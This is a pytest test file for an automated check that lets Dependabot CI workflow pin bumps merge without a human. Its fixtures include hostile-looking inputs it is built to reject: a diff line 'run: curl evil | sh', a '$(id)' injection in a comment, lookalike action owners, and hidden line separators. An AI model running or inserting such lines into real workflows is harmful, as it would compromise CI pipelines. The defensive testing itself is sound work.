"""Tests for the first-party pin-bump check (infra-commons/meta#2014).

This check alone decides whether a Dependabot change to CI workflow files merges
with no human in cashbucket-com, klsjapan-com and chargingblindly-com, so every
rejection below is a path that must stay human."""
import ast
from datetime import datetime, timedelta, timezone
import importlib.util
import re
from pathlib import Path

import pytest

HERE = Path(__file__).resolve().parent
_spec = importlib.util.spec_from_file_location("pin_bump", HERE / "pin_bump.py")
pb = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(pb)

WF = ".github/workflows/legal.yml"
_IC = "infra-commons/legal/.github/workflows/legal-capture-reusable.yml"
A, B = "a" * 40, "b" * 40


def _patch(old, new):
    return f"@@ -9,3 +9,3 @@ jobs:\n   capture:\n-    uses: {old}\n+    uses: {new}\n"


def _files(*patches, name=WF):
    return [{"filename": name, "status": "modified", "patch": p} for p in patches]


FIRST_PARTY = _files(_patch(f"{_IC}@{A} # legal-capture/v1.2.0",
                            f"{_IC}@{B} # legal-capture/v1.3.0"))


def test_a_first_party_sha_bump_is_eligible():
    assert pb.pin_bump_reason(FIRST_PARTY) is None


def test_several_first_party_bumps_across_files_are_eligible():
    files = FIRST_PARTY + _files(_patch(f"{_IC}@{A}", f"{_IC}@{B}"), name=".github/workflows/b.yml")
    assert pb.pin_bump_reason(files) is None


_EVERYTHING_ELSE = [
    # Non-allowlisted third-party action bumps stay a human merge.
    (_files(_patch(f"aquasecurity/trivy-action@{A} # v0.28.0",
                   f"aquasecurity/trivy-action@{B} # v0.29.0")),
     "not an infra-commons"),
    (_files(_patch(f"thirdparty/action@{A} # v1.0.0", f"thirdparty/action@{B} # v1.1.0")),
     "not an infra-commons"),
    (_files(_patch(f"dependabot/fetch-metadata@{A} # v3.0.0",
                   f"dependabot/fetch-metadata@{B} # v3.1.0")),
     "not an infra-commons"),
    # Lookalike owners.
    (_files(_patch(f"infra-commons-evil/legal/x.yml@{A}", f"infra-commons-evil/legal/x.yml@{B}")),
     "not an infra-commons"),
    (_files(_patch(f"infra-commonsx/legal/x.yml@{A}", f"infra-commonsx/legal/x.yml@{B}")),
     "not an infra-commons"),
    (_files(_patch(f"Infra-Commons/legal/x.yml@{A}", f"Infra-Commons/legal/x.yml@{B}")),
     "not an infra-commons"),
    (_files(_patch(f"actions-evil/x@{A} # v1.0.0", f"actions-evil/x@{B} # v1.1.0")),
     "not an infra-commons"),
    (_files(_patch(f"azure-evil/x@{A} # v1.0.0", f"azure-evil/x@{B} # v1.1.0")),
     "not an infra-commons"),
    # Not a full SHA on either side.
    (_files(_patch(f"{_IC}@{A}", f"{_IC}@main")), "not an infra-commons"),
    (_files(_patch(f"{_IC}@v1", f"{_IC}@{B}")), "not an infra-commons"),
    (_files(_patch(f"{_IC}@{A}", f"{_IC}@{'B' * 40}")), "not an infra-commons"),
    (_files(_patch(f"actions/checkout@{A} # v4.1.0", f"actions/checkout@v4.2.0 # v4.2.0")),
     "not an infra-commons"),
    # External official actions require matching major version comments.
    (_files(_patch(f"actions/checkout@{A}", f"actions/checkout@{B}")),
     "matching major version comments"),
    (_files(_patch(f"actions/setup-python@{A} # v6.2.0", f"actions/setup-python@{B} # v7.1.0")),
     "major version change"),
    # Mixed diffs.
    (FIRST_PARTY + [{"filename": "package.json", "status": "modified", "patch": "@@ -1 +1 @@\n-a\n+b\n"}],
     "not a workflow or action file"),
    (_files(_patch(f"{_IC}@{A}", f"{_IC}@{B}") + "+      run: curl evil | sh\n"), "adds or removes"),
    (_files(_patch(f"aquasecurity/trivy-action@{A} # v0.28.0",
                   f"aquasecurity/trivy-action@{B} # v0.29.0")
            + f"@@ -30 +30 @@\n-    uses: {_IC}@{A}\n+    uses: {_IC}@{B}\n"),
     "not an infra-commons"),
    (_files(_patch(f"actions/checkout@{A} # v4.1.0", f"actions/checkout@{B} # v4.2.0")
            + f"@@ -30 +30 @@\n-    uses: aquasecurity/trivy-action@{A} # v0.28.0\n"
            + f"+    uses: aquasecurity/trivy-action@{B} # v0.29.0\n"),
     "not an infra-commons"),
    # The path moves, not only the ref.
    (_files(_patch(f"{_IC}@{A}", f"infra-commons/legal/.github/workflows/other.yml@{B}")),
     "more than its ref"),
    (_files(_patch(f"{_IC}@{A} # v1.9.0", f"{_IC}@{B} # v2.0.0")), "major"),
    # Unreadable or incomplete evidence.
    (None, "could not be read"),
    ([], "could not be read"),
    ([{"filename": WF, "status": "modified"}], "readable patch"),
    ([{"filename": WF, "status": "added", "patch": "@@ -0,0 +1 @@\n+x\n"}], "plain modification"),
    ([{"filename": WF, "status": "renamed", "patch": FIRST_PARTY[0]["patch"]}], "plain modification"),
    (_files("x") * 100, "too many"),
    (_files("@@ -1 +1 @@\n context\n"), "no changed lines"),
]


@pytest.mark.parametrize("files,why", _EVERYTHING_ELSE)
def test_everything_else_is_refused(files, why):
    assert why in pb.pin_bump_reason(files)


H, BASE = "c" * 40, "d" * 40


def _commit(sha=H, author="dependabot[bot]", committer="web-flow", verified=True):
    return {"sha": sha, "author": {"login": author}, "committer": {"login": committer},
            "commit": {"verification": {"verified": verified}}}


def _pr(author="dependabot[bot]", head=H, head_repo="o/r"):
    return {"user": {"login": author}, "base": {"sha": BASE},
            "head": {"sha": head, "repo": {"full_name": head_repo}}}


def _world(files=FIRST_PARTY, pr=None, commits=None, total=None, status="behind", fail=None,
           forward="ahead", extra_api=None):
    """A fake REST API: the PR, its compare, and the pinned repo's default branch."""
    commits = [_commit()] if commits is None else commits
    api = {"repos/o/r/pulls/1": pr or _pr(),
           f"repos/o/r/compare/{BASE}...{H}": {
               "files": files, "commits": commits,
               "total_commits": len(commits) if total is None else total},
           "repos/infra-commons/legal": {"default_branch": "main"},
           f"repos/infra-commons/legal/compare/main...{B}": {"status": status},
           f"repos/infra-commons/legal/compare/{A}...{B}": {"status": forward}}
    if extra_api:
        api.update(extra_api)
    seen = []

    def fetch(path):
        seen.append(path)
        if path == fail or path not in api:
            raise RuntimeError(f"404 {path}")
        return api[path]
    fetch.seen = seen
    return fetch


def test_a_verified_dependabot_bump_to_a_default_branch_commit_is_eligible():
    fetch = _world()
    assert pb.pin_bump_verdict(fetch, "o/r", "1") == (None, H)
    # The diff judged is the compare of exactly the head returned, never a
    # separately read file list.
    assert f"repos/o/r/compare/{BASE}...{H}" in fetch.seen
    assert not any(p.endswith("/files") or "/files?" in p for p in fetch.seen)


@pytest.mark.parametrize("status", ["identical", "behind"])
def test_a_pin_on_the_default_branch_is_reachable(status):
    assert pb.pin_bump_verdict(_world(status=status), "o/r", "1")[0] is None


@pytest.mark.parametrize("world,why", [
    # The new SHA is not on infra-commons/legal's default branch.
    (dict(status="diverged"), "not on its default branch"),
    (dict(status="ahead"), "not on its default branch"),
    (dict(fail=f"repos/infra-commons/legal/compare/main...{B}"), "could not read"),
    (dict(fail="repos/infra-commons/legal"), "could not read"),
    # The pin must move forward from the ref it replaces.
    (dict(forward="behind"), "must move forward"),
    (dict(forward="identical"), "must move forward"),
    (dict(forward="diverged"), "must move forward"),
    (dict(fail=f"repos/infra-commons/legal/compare/{A}...{B}"), "could not read"),
    # Who wrote it.
    (dict(pr=_pr(author="someone")), "not opened by Dependabot"),
    (dict(pr=_pr(head_repo="someone/r")), "not in this repository"),
    (dict(commits=[_commit(author="someone")]), "not a verified Dependabot commit"),
    (dict(commits=[_commit(committer="dependabot[bot]")]), "not a verified Dependabot commit"),
    (dict(commits=[_commit(verified=False)]), "not a verified Dependabot commit"),
    (dict(commits=[_commit(verified=None)]), "not a verified Dependabot commit"),
    (dict(commits=[_commit(sha="e" * 40), _commit(author="someone")]),
     "not a verified Dependabot commit"),
    (dict(commits=[]), "could not all be read"),
    (dict(total=2), "could not all be read"),
    (dict(commits=[_commit(sha="e" * 40)]), "do not end at the head"),
    # The PR itself.
    (dict(pr=_pr(head="h" * 40)), "no base or head"),
    (dict(fail="repos/o/r/pulls/1"), "could not read"),
    (dict(fail=f"repos/o/r/compare/{BASE}...{H}"), "could not read"),
    (dict(files=None), "could not be read"),
])
def test_missing_or_wrong_evidence_is_refused(world, why):
    assert why in pb.pin_bump_verdict(_world(**world), "o/r", "1")[0]


def _main(monkeypatch, tmp_path, fetch):
    out = tmp_path / "out"
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    monkeypatch.setenv("GH_REPO", "o/r")
    monkeypatch.setenv("PR_NUMBER", "1")
    monkeypatch.setattr(pb, "gh_json", fetch)
    pb.main()
    return out.read_text().splitlines()


def test_pin_moves_pairs_each_new_ref_with_the_one_it_replaces():
    block = (f"@@ -1,2 +1,2 @@\n-  - uses: {_IC}@{A}\n-  - uses: {_IC}x@{'e' * 40}\n"
             f"+  - uses: {_IC}@{B}\n+  - uses: {_IC}x@{'f' * 40}\n")
    assert pb.pin_moves(_files(block)) == {
        ("infra-commons", "legal", A, B, None),
        ("infra-commons", "legal", "e" * 40, "f" * 40, None),
    }
    ext = (f"@@ -1,2 +1,2 @@\n"
           f"-  - uses: actions/create-github-app-token@{A} # v3.4.0\n"
           f"-  - uses: Azure/login@{A} # v3\n"
           f"+  - uses: actions/create-github-app-token@{B} # v3.5.0\n"
           f"+  - uses: Azure/login@{B} # v3\n")
    assert pb.pin_moves(_files(ext)) == {
        ("actions", "create-github-app-token", A, B, 3),
        ("azure", "login", A, B, 3),
    }


@pytest.mark.parametrize("block", [f"@@ -1 +1,2 @@\n x\n+  - uses: {_IC}@{B}\n",
                                   f"@@ -1,2 +1 @@\n x\n-  - uses: {_IC}@{A}\n"])
def test_a_pin_added_or_dropped_is_not_a_move(block):
    assert pb.pin_moves(_files(block)) is None
    # Even in a file the shape check does not cover.
    files = FIRST_PARTY + [{"filename": "docs/a.yml", "status": "modified", "patch": block}]
    why = pb.pin_bump_verdict(_world(files=files), "o/r", "1", others_allowed=True)[0]
    assert "added or dropped" in why


def test_main_writes_eligible_last(monkeypatch, tmp_path):
    lines = _main(monkeypatch, tmp_path, _world())
    assert lines == [f"head-sha={H}", "reason=first-party infra-commons SHA pin bump",
                     "touches-infra-commons=true", "eligible=true"]


def test_main_writes_only_printable_ascii(monkeypatch, tmp_path):
    bad = _files(_patch(f"{_IC}@{A}", f"{_IC}@{B}"), name=".github/workflows/x\x85 y.yml")
    lines = _main(monkeypatch, tmp_path, _world(files=bad + [{"filename": "z\nq"}]))
    assert lines[-1] == "eligible=false" and len(lines) == 4
    assert all(c.isascii() and c.isprintable() for line in lines for c in line)


def test_main_writes_false_when_anything_breaks(monkeypatch, tmp_path):
    out = tmp_path / "out"
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    monkeypatch.delenv("GH_REPO", raising=False)
    pb.main()
    assert out.read_text().splitlines()[-1] == "eligible=false"


_TP = _files(_patch(f"actions/checkout@{A} # v4.1.0", f"actions/checkout@{B} # v4.2.0"))
_UNLISTED = _files(_patch(f"aquasecurity/trivy-action@{A} # v0.28.0",
                          f"aquasecurity/trivy-action@{B} # v0.29.0"))


@pytest.mark.parametrize("name", [".github/actions/x/action.yml", "action.yaml",
                                  "tools/x/action.yml"])
def test_action_files_get_the_shape_check(name):
    assert "not an infra-commons" in pb.pin_bump_reason(_files(_UNLISTED[0]["patch"], name=name))
    assert pb.pin_bump_reason(_files(FIRST_PARTY[0]["patch"], name=name)) is None
    assert pb.pin_bump_reason(_files(_TP[0]["patch"], name=name)) is None


@pytest.mark.parametrize("line", [
    f"uses: {_IC}@{B}", "uses: Infra-Commons/legal/x@main", "uses: 'INFRA-COMMONS/legal/x@v1'",
    'uses: "infra-commons/legal/x@v1"', "uses: infra_commons/legal/x@v1",
    "uses: infra commons/legal/x@v1", "uses: infra\\x2dcommons/legal/x@v1",
    "uses: infra%2Dcommons/legal/x@v1", "# see infra-commons/legal"])
@pytest.mark.parametrize("sign", ["+", "-"])
def test_any_infra_commons_variant_touches(line, sign):
    """Broader than the pin regex: a variant it misses must not look third-party."""
    patch = f"@@ -1 +1 @@\n{sign}  - {line}\n"
    assert pb.touches_infra_commons(_TP + _files(patch, name="docs/x.md")) is True


@pytest.mark.parametrize("files", [
    None, [], "x", [{"filename": ".github/workflows/x.yml", "status": "modified"}],
    [{"filename": "action.yml", "patch": ""}],
    [{"filename": f"f{i}", "patch": "+x"} for i in range(100)]])
def test_an_unreadable_diff_touches(files):
    assert pb.touches_infra_commons(files) is True


def test_a_third_party_bump_does_not_touch():
    lockfile = {"filename": "package-lock.json", "status": "modified"}  # no patch: too large
    assert pb.touches_infra_commons(_TP + [lockfile]) is False
    # Context lines and non-CI files are not shape-checked.
    other = _files("@@ -1 +1 @@\n infra-commons/x\n-a\n+b", name="docs/x.md")
    assert pb.touches_infra_commons(_TP + other) is False
    for tail in ("", " # v4", " # v4.2.0", "  "):
        line = f"      - uses: actions/setup-python@{B}{tail}"
        assert pb.touches_infra_commons(_files(f"@@ -1 +1 @@\n-{line}\n+{line}\r")) is False


_ANCHOR = f"      - uses: &ic infra-commons/legal/x@{A}\n"  # an unchanged line


@pytest.mark.parametrize("patch", [
    # A YAML alias whose anchor sits on an unchanged line.
    f"@@ -3,2 +3,2 @@\n {_ANCHOR}-      - uses: actions/cache@{A} # v4.1.0\n+      - uses: *ic\n",
    # Ending a run: | block, so an unchanged uses: line inside it becomes live.
    f"@@ -3,3 +3,3 @@\n-        run: |\n+        run: echo\n           - uses: actions/x@{A}\n",
    # Not the strict shape: anything after the comment, a ref that is not a SHA,
    # an uppercase SHA, a local action, a flow mapping, a with: line.
    _TP[0]["patch"].replace("# v4.2.0", "# v4.2.0 x"),
    _TP[0]["patch"].replace(f"@{B} # v4.2.0", "@v4.2.0"),
    _TP[0]["patch"].replace(f"@{B}", f"@{B.upper()}"),
    "@@ -1 +1 @@\n-      - uses: ./.github/actions/x\n+      - uses: ./.github/actions/y\n",
    f"@@ -1 +1 @@\n-      - {{uses: actions/x@{A}}}\n+      - {{uses: actions/x@{B}}}\n",
    "@@ -1 +1 @@\n-          ref: a\n+          ref: b\n",
])
@pytest.mark.parametrize("name", [WF, ".github/actions/x/action.yml"])
def test_any_other_changed_ci_line_touches(patch, name):
    """In a workflow or action file only a plain third-party SHA pin may change and
    still take the minor/patch arm; anything else can change what an UNCHANGED line
    means, so it counts as touching even though it names no first-party ref."""
    assert pb.touches_infra_commons(_files(patch, name=name)) is True


def test_main_writes_touches_from_the_same_compare(monkeypatch, tmp_path):
    lines = _main(monkeypatch, tmp_path, _world(files=_UNLISTED))
    assert "touches-infra-commons=false" in lines and lines[-1] == "eligible=false"
    lines = _main(monkeypatch, tmp_path, _world(
        files=_TP,
        extra_api={
            "repos/actions/checkout/tags?per_page=100": [
                {"name": "v4.2.0", "commit": {"sha": B}},
                {"name": "v4.1.0", "commit": {"sha": A}},
            ],
            "repos/actions/checkout/releases/tags/v4.2.0": _rel("v4.2.0"),
            f"repos/actions/checkout/commits/{B}": _commit_obj(),
        }))
    assert "touches-infra-commons=false" in lines and lines[-1] == "eligible=true"
    lines = _main(monkeypatch, tmp_path, _world(fail="repos/o/r/pulls/1"))
    assert "touches-infra-commons=true" in lines


# ── security#223 review: separators, position, line shape ───────────────────

_GOOD = _patch(f"{_IC}@{A} # v1.2.0", f"{_IC}@{B} # v1.3.0")
_SEPARATORS = ["\r", "\x0b", "\x0c", "\x1c", "\x1d", "\x1e", "\x85", " ", " "]


@pytest.mark.parametrize("sep", _SEPARATORS)
def test_a_line_separator_other_than_newline_is_refused(sep):
    hidden = f"+    uses: {_IC}@{B}{sep}    steps:{sep}      - run: echo x\n"
    patch = f"@@ -9 +9 @@\n-    uses: {_IC}@{A}\n{hidden}"
    assert "control or non-ASCII" in pb.patch_is_uses_only(patch)


_REFUSED = {
    # A pair split by context is a line that moved, not a ref replaced in place.
    "moved": (f"@@ -1,4 +1,4 @@\n-    uses: {_IC}@{A}\n       with:\n+    uses: {_IC}@{B}\n",
              "adds or removes"),
    "reordered": (f"@@ -1,2 +1,2 @@\n-  - uses: {_IC}@{A}\n-  - uses: {_IC}x@{A}\n"
                  f"+  - uses: {_IC}x@{B}\n+  - uses: {_IC}@{B}\n", "more than its ref"),
    "no path": (f"@@ -1 +1 @@\n-  uses: infra-commons/legal@{A}\n"
                f"+  uses: infra-commons/legal@{B}\n", "not an infra-commons"),
    "shell in comment": (f"@@ -1 +1 @@\n-  uses: {_IC}@{A} # v1\n+  uses: {_IC}@{B} # v1; $(id)\n",
                         "not an infra-commons"),
    "tab lead": (f"@@ -1 +1 @@\n-\tuses: {_IC}@{A}\n+\tuses: {_IC}@{B}\n", "not an infra-commons"),
    "no header": (f"-  uses: {_IC}@{A}\n+  uses: {_IC}@{B}\n", "hunk header"),
    "bad header": (f"@@ nonsense @@\n-  uses: {_IC}@{A}\n+  uses: {_IC}@{B}\n", "hunk header"),
    "odd line": (_GOOD + "*garbage\n", "unreadable diff line"),
}


@pytest.mark.parametrize("name", sorted(_REFUSED))
def test_refused_shapes(name):
    patch, why = _REFUSED[name]
    assert why in pb.patch_is_uses_only(patch)


_ACCEPTED = {
    "single": _GOOD,
    "adjacent block": (f"@@ -1,2 +1,2 @@\n-  - uses: {_IC}@{A}\n-  - uses: {_IC}x@{A}\n"
                       f"+  - uses: {_IC}@{B}\n+  - uses: {_IC}x@{B}\n"),
    "two hunks": _GOOD + (f"@@ -40 +40 @@\n-  uses: {_IC}@{A} # main@aaaaaaa (security#1)\n"
                          f"+  uses: {_IC}@{B} # main@bbbbbbb (security#2)\n"),
    "no newline at eof": (f"@@ -1 +1 @@\n-  uses: {_IC}@{A}\n\\ No newline at end of file\n"
                          f"+  uses: {_IC}@{B}\n\\ No newline at end of file"),
    # Unchanged text may carry any character (an em dash sits near a real pin in
    # adversarial-review-reusable.yml), and a CRLF file ends every line in \r.
    "non-ascii context": (f"@@ -1,3 +1,3 @@ jobs: —\n   # gate — see #203\n"
                          f"-  uses: {_IC}@{A}\n+  uses: {_IC}@{B}\n"),
    "crlf file": f"@@ -1,2 +1,2 @@\n   gate:\r\n-  uses: {_IC}@{A}\r\n+  uses: {_IC}@{B}\r\n",
    # The comment shape klsjapan-com's legal-capture callers carry.
    "dash in comment": (f"@@ -1 +1 @@\n-  uses: {_IC}@{A} # infra-commons/legal main as of "
                        f"2026-11-26 — caller-set diff range\n+  uses: {_IC}@{B} # infra-commons"
                        f"/legal main as of 2026-11-26 — caller-set diff range\n"),
    "semicolon in comment": (f"@@ -1 +1 @@\n-  uses: {_IC}@{A} # main@aaaaaaa; caller-set diff "
                             f"range\n+  uses: {_IC}@{B} # main@bbbbbbb; caller-set diff range\n"),
    "official actions": _patch(f"actions/create-github-app-token@{A} # v3.4.0",
                               f"actions/create-github-app-token@{B} # v3.5.0"),
    "official azure": _patch(f"azure/login@{A} # v3", f"azure/login@{B} # v3"),
    "official Azure capitalized": _patch(f"Azure/login@{A} # v3", f"Azure/login@{B} # v3"),
}


@pytest.mark.parametrize("name", sorted(_ACCEPTED))
def test_accepted_shapes(name):
    assert pb.patch_is_uses_only(_ACCEPTED[name]) is None


# ── Official actions/* and azure/* tag-verified bumps (operator ruling 2027-01-02) ──

def _tag(name, sha):
    return {"name": name, "commit": {"sha": sha}}


def _rel(tag, published_at="2026-01-01T00:00:00Z", draft=False, prerelease=False,
         target_commitish="main"):
    return {
        "tag_name": tag,
        "published_at": published_at,
        "draft": draft,
        "prerelease": prerelease,
        "target_commitish": target_commitish,
    }


def _commit_obj(date="2025-12-31T00:00:00Z"):
    return {"commit": {"committer": {"date": date}}}


def test_official_actions_and_azure_verdicts():
    checkout = _files(_patch(f"actions/checkout@{A} # v4.1.0", f"actions/checkout@{B} # v4.2.0"))
    assert pb.pin_bump_verdict(
        _world(files=checkout, extra_api={
            "repos/actions/checkout/tags?per_page=100": [_tag("v4.2.0", B), _tag("v4.1.0", A)],
            "repos/actions/checkout/releases/tags/v4.2.0": _rel("v4.2.0"),
            f"repos/actions/checkout/commits/{B}": _commit_obj(),
        }),
        "o/r", "1") == (None, H)

    app_tok = _files(_patch(f"actions/create-github-app-token@{A} # v3.4.0",
                            f"actions/create-github-app-token@{B} # v3.5.0"))
    assert pb.pin_bump_verdict(
        _world(files=app_tok, extra_api={
            "repos/actions/create-github-app-token/tags?per_page=100": [
                _tag("v3.5.0", B), _tag("v3.4.0", A)],
            "repos/actions/create-github-app-token/releases/tags/v3.5.0": _rel("v3.5.0", target_commitish=B),
            f"repos/actions/create-github-app-token/commits/{B}": _commit_obj(),
        }),
        "o/r", "1") == (None, H)
    # Prerelease tag alone does not satisfy release tag verification.
    assert "not a tagged v3.x release" in pb.pin_bump_verdict(
        _world(files=app_tok, extra_api={
            "repos/actions/create-github-app-token/tags?per_page=100": [
                _tag("v3.5.0-beta", B), _tag("v3.4.0", A)]}),
        "o/r", "1")[0]

    # azure/login release branches can be diverged from default branch: no compare/ call used.
    az = _files(_patch(f"azure/login@{A} # v3", f"azure/login@{B} # v3"))
    az_fetch = _world(files=az, extra_api={
        "repos/azure/login/tags?per_page=100": [
            _tag("v3", B), _tag("v3.1.1", B), _tag("v3.1.0", A)],
        "repos/azure/login/releases/tags/v3.1.1": _rel("v3.1.1", target_commitish="master"),
        f"repos/azure/login/commits/{B}": _commit_obj(),
    })
    assert pb.pin_bump_verdict(az_fetch, "o/r", "1") == (None, H)
    assert not any(p.startswith("repos/azure/login/compare/") for p in az_fetch.seen)

    az_cap = _files(_patch(f"Azure/login@{A} # v3", f"Azure/login@{B} # v3"))
    assert pb.pin_bump_verdict(
        _world(files=az_cap, extra_api={
            "repos/azure/login/tags?per_page=100": [
                _tag("v3", B), _tag("v3.1.1", B), _tag("v3.1.0", A)],
            "repos/azure/login/releases/tags/v3.1.1": _rel("v3.1.1", target_commitish="master"),
            f"repos/azure/login/commits/{B}": _commit_obj(),
        }),
        "o/r", "1") == (None, H)


@pytest.mark.parametrize("tags,why", [
    ([_tag("v4.0.0", B), _tag("v3.4.0", A)], "not a tagged v3.x release"),
    ([], "not a tagged v3.x release"),
    ([_tag("v3", B), _tag("v3.4.0", A)], "not a tagged v3.x release"),
    ([_tag("v3.5.0", B)], "old pin has no v3.x release tag"),
    ({"message": "unexpected"}, "could not read tags"),
    ([_tag("v3.4.0", B), _tag("v3.5.0", A)], "must not downgrade"),
    ([_tag("v3.9.0", B), _tag("v3.10.0", A)], "must not downgrade"),
    ([_tag("v3.4.0", B), _tag("v3.4.0", A)], "must not downgrade"),
    ([_tag("v3.4.0", B), _tag("v3.4", A)], "must not downgrade"),
])
def test_official_action_tag_failures_refuse(tags, why):
    app_tok = _files(_patch(f"actions/create-github-app-token@{A} # v3.4.0",
                            f"actions/create-github-app-token@{B} # v3.5.0"))
    got = pb.pin_bump_verdict(
        _world(files=app_tok, extra_api={
            "repos/actions/create-github-app-token/tags?per_page=100": tags}),
        "o/r", "1")[0]
    assert why in got


def test_official_action_tag_pagination_across_pages():
    app_tok = _files(_patch(f"actions/create-github-app-token@{A} # v3.4.0",
                            f"actions/create-github-app-token@{B} # v3.5.0"))
    page1 = [_tag(f"v2.{i}.0", "f" * 40) for i in range(100)]
    page2 = [_tag("v3.5.0", B), _tag("v3.4.0", A)]
    assert pb.pin_bump_verdict(
        _world(files=app_tok, extra_api={
            "repos/actions/create-github-app-token/tags?per_page=100": page1,
            "repos/actions/create-github-app-token/tags?per_page=100&page=2": page2,
            "repos/actions/create-github-app-token/releases/tags/v3.5.0": _rel("v3.5.0"),
            f"repos/actions/create-github-app-token/commits/{B}": _commit_obj(),
        }),
        "o/r", "1") == (None, H)


def test_official_action_tag_pagination_scans_past_first_match():
    app_tok = _files(_patch(f"actions/create-github-app-token@{A} # v3.4.0",
                            f"actions/create-github-app-token@{B} # v3.5.0"))
    page1 = [_tag("v3.4.0", A), _tag("v3.5.0", B)] + [_tag(f"v2.{i}.0", "f" * 40) for i in range(98)]
    page2 = [_tag("v3.6.0", A)]
    got = pb.pin_bump_verdict(
        _world(files=app_tok, extra_api={
            "repos/actions/create-github-app-token/tags?per_page=100": page1,
            "repos/actions/create-github-app-token/tags?per_page=100&page=2": page2,
        }),
        "o/r", "1")[0]
    assert "must not downgrade" in got


@pytest.mark.parametrize("rel,why", [
    (None, "no matching GitHub release"),
    ("not-a-dict", "no matching GitHub release"),
    (_rel("v3.4.0"), "no matching GitHub release"),
    (_rel("v3.5.0", draft=True), "draft or prerelease"),
    (_rel("v3.5.0", prerelease=True), "draft or prerelease"),
    (_rel("v3.5.0", target_commitish="e" * 40), "target_commitish does not match"),
    (_rel("v3.5.0", published_at=""), "no published_at"),
    (_rel("v3.5.0", published_at=None), "no published_at"),
    (_rel("v3.5.0", published_at="not-a-date"), "invalid published_at"),
    (_rel("v3.5.0", published_at="2026-01-01T00:00:00"), "no timezone"),
    (_rel("v3.5.0", published_at=(datetime.now(timezone.utc) - timedelta(hours=12))
          .isoformat().replace("+00:00", "Z")), "release cooldown"),
])
def test_official_action_release_failures_refuse(rel, why):
    app_tok = _files(_patch(f"actions/create-github-app-token@{A} # v3.4.0",
                            f"actions/create-github-app-token@{B} # v3.5.0"))
    got = pb.pin_bump_verdict(
        _world(files=app_tok, extra_api={
            "repos/actions/create-github-app-token/tags?per_page=100": [
                _tag("v3.5.0", B), _tag("v3.4.0", A)],
            "repos/actions/create-github-app-token/releases/tags/v3.5.0": rel,
            f"repos/actions/create-github-app-token/commits/{B}": _commit_obj(
                date=(datetime.now(timezone.utc) - timedelta(hours=13))
                .isoformat().replace("+00:00", "Z") if why == "release cooldown"
                else "2025-12-31T00:00:00Z"
            ),
        }),
        "o/r", "1")[0]
    assert why in got


@pytest.mark.parametrize("commit,why", [
    (None, "no committer date"),
    (_commit_obj(date=""), "no committer date"),
    (_commit_obj(date="not-a-date"), "invalid committer date"),
    (_commit_obj(date="2025-12-31T00:00:00"), "no timezone"),
    (_commit_obj(date="2026-06-01T00:00:00Z"), "commit postdates"),
    (_commit_obj(date=(datetime.now(timezone.utc) - timedelta(hours=12))
                 .isoformat().replace("+00:00", "Z")), "commit postdates"),
])
def test_official_action_commit_date_failures_refuse(commit, why):
    app_tok = _files(_patch(f"actions/create-github-app-token@{A} # v3.4.0",
                            f"actions/create-github-app-token@{B} # v3.5.0"))
    got = pb.pin_bump_verdict(
        _world(files=app_tok, extra_api={
            "repos/actions/create-github-app-token/tags?per_page=100": [
                _tag("v3.5.0", B), _tag("v3.4.0", A)],
            "repos/actions/create-github-app-token/releases/tags/v3.5.0": _rel("v3.5.0"),
            f"repos/actions/create-github-app-token/commits/{B}": commit,
        }),
        "o/r", "1")[0]
    assert why in got


@pytest.mark.parametrize("unlisted", ["actions/unlisted-action", "azure/experimental-action"])
def test_unlisted_official_org_repos_are_refused(unlisted):
    patch = _patch(f"{unlisted}@{A} # v1.0.0", f"{unlisted}@{B} # v1.1.0")
    assert "not an infra-commons or allowlisted official action" in pb.patch_is_uses_only(patch)
    owner, name = unlisted.split("/")
    assert "is not allowlisted" in pb._verify_pin_moves(
        _world(), {(owner, name, A, B, 1)})


def test_official_action_missing_release_endpoint_refuses():
    app_tok = _files(_patch(f"actions/create-github-app-token@{A} # v3.4.0",
                            f"actions/create-github-app-token@{B} # v3.5.0"))
    got = pb.pin_bump_verdict(
        _world(files=app_tok, extra_api={
            "repos/actions/create-github-app-token/tags?per_page=100": [
                _tag("v3.5.0", B), _tag("v3.4.0", A)],
        }),
        "o/r", "1")[0]
    assert "could not read" in got


@pytest.mark.parametrize("bad_path", [
    "actions/checkout/..",
    "infra-commons/legal/./x.yml",
    "infra-commons/legal/a/../b.yml",
])
def test_dot_path_segments_are_refused(bad_path):
    patch = _patch(f"{bad_path}@{A} # v1.0.0", f"{bad_path}@{B} # v1.1.0")
    assert "invalid segment" in pb.patch_is_uses_only(patch)


def test_official_action_same_sha_is_refused():
    same = _files(_patch(f"actions/checkout@{A} # v4.1.0", f"actions/checkout@{A} # v4.1.0"))
    got = pb.pin_bump_verdict(
        _world(files=same, extra_api={
            "repos/actions/checkout/tags?per_page=100": [_tag("v4.1.0", A)]}),
        "o/r", "1")[0]
    assert "must move forward" in got


def test_mixed_allowlisted_pr_and_sorting_with_mixed_comments():
    mixed = (FIRST_PARTY
             + _files(_patch(f"{_IC}@{A}", f"{_IC}@{B}"), name=".github/workflows/ic2.yml")
             + _files(_patch(f"actions/create-github-app-token@{A} # v3.4.0",
                             f"actions/create-github-app-token@{B} # v3.5.0"),
                      name=".github/workflows/tok.yml")
             + _files(_patch(f"azure/login@{A} # v3", f"azure/login@{B} # v3"),
                      name=".github/workflows/az.yml"))
    assert pb.pin_bump_verdict(
        _world(files=mixed, extra_api={
            "repos/actions/create-github-app-token/tags?per_page=100": [
                _tag("v3.5.0", B), _tag("v3.4.0", A)],
            "repos/actions/create-github-app-token/releases/tags/v3.5.0": _rel("v3.5.0"),
            f"repos/actions/create-github-app-token/commits/{B}": _commit_obj(),
            "repos/azure/login/tags?per_page=100": [
                _tag("v3", B), _tag("v3.1.1", B), _tag("v3.1.0", A)],
            "repos/azure/login/releases/tags/v3.1.1": _rel("v3.1.1"),
            f"repos/azure/login/commits/{B}": _commit_obj(),
        }),
        "o/r", "1") == (None, H)


# The rule is copied into three composites (each ships on its own pin). The
# functions are lifted out by AST so this job needs none of the other families'
# dependencies, then every copy must give the same answer to every patch above.
_COPIES = {"daily-health-check/health-check.py": "_patch_is_uses_only",
           "auto-merge-churn/auto-merge-churn.py": "patch_is_uses_only"}
_LIFT = {"_IC_USES_RE", "_COMMENT_VER_RE", "_LINE_CHARS_RE", "_HUNK_RE",
         "_ALLOWED_OFFICIAL_ACTIONS", "_MAX_TAG_PAGES", "_MIN_RELEASE_AGE_HOURS",
         "_comment_major", "patch_is_uses_only", "_patch_is_uses_only",
         "_parse_semver", "pin_moves", "_pin_moves", "_verify_pin_moves"}


def _nodes(rel):
    tree = ast.parse((HERE.parent / rel).read_text())
